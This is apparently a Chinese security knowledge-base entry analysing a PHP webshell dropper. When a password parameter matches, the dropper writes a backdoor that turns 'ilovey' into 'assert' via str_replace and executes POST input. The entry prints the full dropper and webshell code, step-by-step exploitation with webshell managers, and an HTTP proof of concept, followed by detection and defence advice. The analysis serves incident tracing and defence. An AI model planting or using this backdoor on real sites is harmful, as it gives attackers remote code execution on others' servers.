---
id: web-php-rce-webshell-writer-str-replace-func-name-backdoor
title: PHP 写马脚本分析：口令参数 GET[1]=GET.fPZ87 命中后向 t.php 追加一句话，函数名由请求参数经 str_replace(vey→ert、ilo→ass) 变形（ilovey→assert）再以 $_POST[1] 为代码执行
type: scenario
domain: web
path: web/php/rce
technique: webshell-writer-str-replace-function-name-transform
tags:
- php
- webshell
- rce
- dropper
- backdoor-writer
- str-replace
- obfuscation
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:07:15+08:00'
  notes: 已对照原文源码与图 47/48 核对；口令 GET[1]=GET.fPZ87、fopen('t.php','a') 写入模板、str_replace vey→ert/ilo→ass 使 ilovey→assert、路径 /include/mysql_conn.php 与 t.php?2=ilovey 用法均一致
url: /docs/web/php/rce/web-php-rce-webshell-writer-str-replace-func-name-backdoor/
draft: false
kb_aliases:
- str_replace 变形函数名
- ilovey 变 assert
- 写马脚本
- 后门写入器
- fopen fwrite 写一句话
- 口令触发写后门
- GET.fPZ87
- 二次入口后门
---

## 一句话结论

可疑文件 `mysql_conn.php` 其实是个“写马脚本”：`if(!empty($_GET[1]) && $_GET[1]=='GET.fPZ87'){ $_=@fopen('t.php','a'); @fwrite($_,"<?php \$_=str_replace('ilo','ass',str_replace('vey','ert',\$_GET[2]));@\$_(\$_POST[1]);?>"); @fclose($_); }` —— 口令参数 `1=GET.fPZ87` 命中后向 t.php 追加一个“靠请求参数拼函数名”的一句话后门：访问 t.php 时 `$_GET[2]` 的值先经 `str_replace('vey','ert',…)` 再经 `str_replace('ilo','ass',…)`，`2=ilovey` → `ilo`+`vey` → `ass`+`ert` = `assert`，随后 `assert($_POST[1])` 执行代码。连接方式：t.php `?2=ilovey`，POST `1=<php code>`。

## 原理

- **第一段（写马器）**：`mysql_conn.php` 没有直接 eval/assert；只有 `$_GET[1] == 'GET.fPZ87'` 成立时才 `fopen('t.php','a')` + `fwrite(…)` 写出固定模板（追加模式），再 `fclose`。口令不对什么都不做，属“带口令的落马脚本”。
- **第二段（写出的 t.php）**：
  ```php
  <?php $_=str_replace('ilo','ass',str_replace('vey','ert',$_GET[2]));@$_($_POST[1]);?>
  ```
  - 内层 `str_replace('vey','ert', $s)`：`vey` → `ert`；外层 `str_replace('ilo','ass', …)`：`ilo` → `ass`。
  - 输入 `ilovey`：内层 → `ilo`+`ert` = `iloert`；外层 → `ass`+`ert` = `assert`。
  - 于是 `$_` = `assert`，`@$_($_POST[1])` = `assert($_POST[1])`（PHP 5/7.0 字符串断言）→ 代码执行。
- **两段式的意义**：主文件只做“条件写文件”，落地的后门运行时才由请求参数拼出函数名——源码/静态特征里没有 assert 字面量，主文件也不直接执行请求内容。
- **分析要点（溯源）**：看到 `fwrite` 写入含 `<?php` 的模板 → 逐层代入 `str_replace` 看什么输入能变成函数名（`ilovey`→`assert`）；看到 `$_GET[1]` 与固定口令比较 → 口令为 1=GET.fPZ87；两项拼起来就是完整利用：先触发写 t.php，再以 `?2=ilovey` 连 t.php、密码 1。

## 触发条件

- 站点存在含“口令比较 + fwrite 写 PHP 模板”的脚本文件（本例 mysql_conn.php），且 web 目录可写、能创建 t.php。
- PHP 5/7.0（assert 字符串断言可用）。
- `$_GET[1]`/`$_GET[2]` 等数字下标参数被 PHP 正常接收（query 里写 `1=…&2=…`）。

## 利用步骤

1. 请求 `mysql_conn.php?1=GET.fPZ87` 触发写入（可在文件目录看到新出现的 t.php）。
2. 请求 t.php：`?2=ilovey`（变形为 assert）并 POST `1=phpinfo();` 执行代码。
3. 用菜刀/蚁剑连接 t.php，地址带 `2=ilovey`，密码 1。
4. 若 t.php 已存在/追加写入无妨（模板固定）。

## PoC

```http
GET /include/mysql_conn.php?1=GET.fPZ87 HTTP/1.1

POST /include/t.php?2=ilovey HTTP/1.1
Content-Type: application/x-www-form-urlencoded

1=phpinfo();
```

## 变体与关联

- “请求参数当函数名”的同族 webshell：`web-php-rce-webshell-array-filter-base64-callback-params`、`web-php-rce-webshell-eval-assert-variable-function-version`、`web-php-rce-obfuscated-backdoor-variable-function-tricks`。
- 用 `str_replace` 变形函数名与“拆分拼接函数名”思路一致（`web-php-rce-assert-oneshell-request-waf-callback-base64-bypass`），都是让源码里不出现 assert 字面量。
- 写马器本身常由上传/文件包含/写入类漏洞落地；口令式 `===`/`==` 固定串比较可作溯源时的 IOC 关键字。

## 检测与防御

- 静态查杀关注：`fwrite`/`fputs` 写入含 `<?php` 的字符串模板、嵌套 `str_replace` 生成函数名、`$_GET[数字]` 与固定口令串（如 `=='GET.fPZ87'`）比较。
- 文件完整性监控：Web 目录新增 `.php` 文件与时序异常（访问某文件后随即出现新 .php）；收敛目录写权限。
- PHP 7.1+ 禁用字符串 assert（缓解 assert 写法）；彻底修复需定位并堵住落马入口。
